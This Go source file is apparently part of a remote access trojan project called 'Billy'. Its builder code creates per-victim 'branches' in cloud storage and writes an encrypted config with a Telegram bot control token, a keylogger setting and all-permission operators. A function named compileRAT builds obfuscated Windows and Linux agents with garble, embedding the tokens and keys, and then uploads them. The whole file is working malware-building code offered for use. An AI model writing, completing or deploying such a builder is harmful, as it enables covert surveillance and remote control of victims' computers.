package builder

import (
	"Billy/internal/branch"
	"Billy/internal/cli"
	"Billy/internal/config"
	"Billy/internal/encryption"
	"Billy/internal/errs"
	"Billy/internal/storage"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

func GetBranches(storage storage.CloudStorage, branchManager *branch.Manager) ([]*branch.Branch, error) {
	if err := storage.CheckTokenValid(); err != nil {
		return nil, err
	}

	if err := initStorageStructure(storage); err != nil {
		return nil, err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return nil, err
	}

	return branches, nil
}

func AddBranch(storageInfo *storage.StorageInfo, storage storage.CloudStorage, branchManager *branch.Manager, branchName, controlChannelToken, telegramID string) error {
	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := initStorageStructure(storage); err != nil {
		return err
	}

	randomPath := filepath.Join(config.BranchesDir, generateRandomPath(32))

	branch := &branch.Branch{
		Name:    branchName,
		Path:    randomPath,
		Comment: "",
		Created: time.Now(),
	}

	encryptionKeys := encryption.NewEncryptionKeys()

	tmpDir, err := os.MkdirTemp("", "billy_branch_*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(tmpDir)

	if err := branchManager.Create(branch); err != nil {
		return err
	}

	if err := createLocalBranchStructure(tmpDir, controlChannelToken, telegramID, *encryptionKeys); err != nil {
		return err
	}

	if err := compileRAT(storage, tmpDir, controlChannelToken, branch.Path, *encryptionKeys, storageInfo.Name); err != nil {
		return err
	}

	remotePath := branch.Path
	return storage.UploadDir(tmpDir, remotePath)

}

func createLocalBranchStructure(tmpDir string, botToken, telegramID string, encryptionKeys encryption.EncryptionKeys) error {
	os.MkdirAll(filepath.Join(tmpDir, config.BinDir), 0755)
	os.MkdirAll(filepath.Join(tmpDir, config.LogsDir), 0755)

	branchConfig := map[string]interface{}{
		"General": map[string]interface{}{
			"Keylogger": 0,
			"bot_token": botToken,
		},
		"Users": map[string]interface{}{
			telegramID: map[string]interface{}{
				"language": "eng",
				"permissions": map[string][]string{
					"allowed":   {"ALL"},
					"forbidden": {},
				},
			},
		},
	}

	encryptedConfig, err := encryptConfig(branchConfig, encryptionKeys.ConfigKey, encryptionKeys.Salt)
	if err != nil {
		return err
	}

	if err := os.WriteFile(filepath.Join(tmpDir, config.BranchConfigFile), []byte(encryptedConfig), 0644); err != nil {
		return err
	}

	os.WriteFile(filepath.Join(tmpDir, config.LogsDir, config.LogFile), []byte{}, 0644)

	return nil
}

func encryptConfig(config map[string]interface{}, key string, salt string) (string, error) {
	data, err := json.Marshal(config)
	if err != nil {
		return "", err
	}
	encrypted, err := encryption.Encrypt(string(data), key, salt)
	if err != nil {
		return "", err
	}
	return encrypted, nil
}

func generateRandomPath(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	rand.Read(b)
	for i := range b {
		b[i] = chars[int(b[i])%len(chars)]
	}
	return string(b)
}

func compileRAT(storage storage.CloudStorage, tmpDir string, controlChannelToken, branchPath string, encryptionKeys encryption.EncryptionKeys, storageName string) error {
	pkgPath := config.AgentInjectedPath
	outputPathLinux := filepath.Join(tmpDir, config.BinDir, config.AgentFileNameLinux)
	outputPathWindows := filepath.Join(tmpDir, config.BinDir, config.AgentFileNameWindows)

	encryptionKeysJson, err := encryptionKeys.GetWithJson()
	if err != nil {
		return err
	}

	ldflags := fmt.Sprintf("-s -w -X '%[1]s.RawControlChannelToken=%[2]s' "+
		"-X '%[1]s.RawBranchPath=%[3]s' "+
		"-X '%[1]s.RawEncryptionKeys=%[4]s' "+
		"-X '%[1]s.RawCloudStorageName=%[5]s'"+
		"-X '%[1]s.RawCloudStorageToken=%[6]s' ",
		pkgPath, controlChannelToken, branchPath, string(encryptionKeysJson), storageName, storage.GetToken())

	cmdWindows := exec.Command("garble", "-tiny", "-literals", "build",
		"-ldflags", ldflags,
		"-o", outputPathWindows,
		config.AgentMainFile)
	cmdLinux := exec.Command("garble", "-tiny", "-literals", "build",
		"-ldflags", ldflags,
		"-o", outputPathLinux,
		config.AgentMainFile)

	cmdWindows.Env = append(os.Environ(),
		"GOOS=windows",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)
	cmdLinux.Env = append(os.Environ(),
		"GOOS=linux",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)

	cli.InfoPrefix("Compiling Billy for linux...")
	if _, err := cmdLinux.CombinedOutput(); err != nil {
		return err
	}

	cli.InfoPrefix("Compiling Billy for windows...")
	if _, err := cmdWindows.CombinedOutput(); err != nil {
		return err
	}

	return nil
}

func DeleteBranch(storage storage.CloudStorage, branchManager *branch.Manager, branchName string) error {
	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := initStorageStructure(storage); err != nil {
		return err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	var branch *branch.Branch
	for _, b := range branches {
		if b.Name == branchName {
			branch = b
		}
	}

	if branch == nil {
		return errs.ErrStorageInvalidBranchName
	}

	if err := branchManager.Delete(branch.Name); err != nil {
		return err
	}

	if err := storage.Delete(branch.Path, true); err != nil {
		return err
	}

	return nil
}

func ManageBranch(storage storage.CloudStorage) error {
	if err := initStorageStructure(storage); err != nil {
		return err
	}

	return nil
}
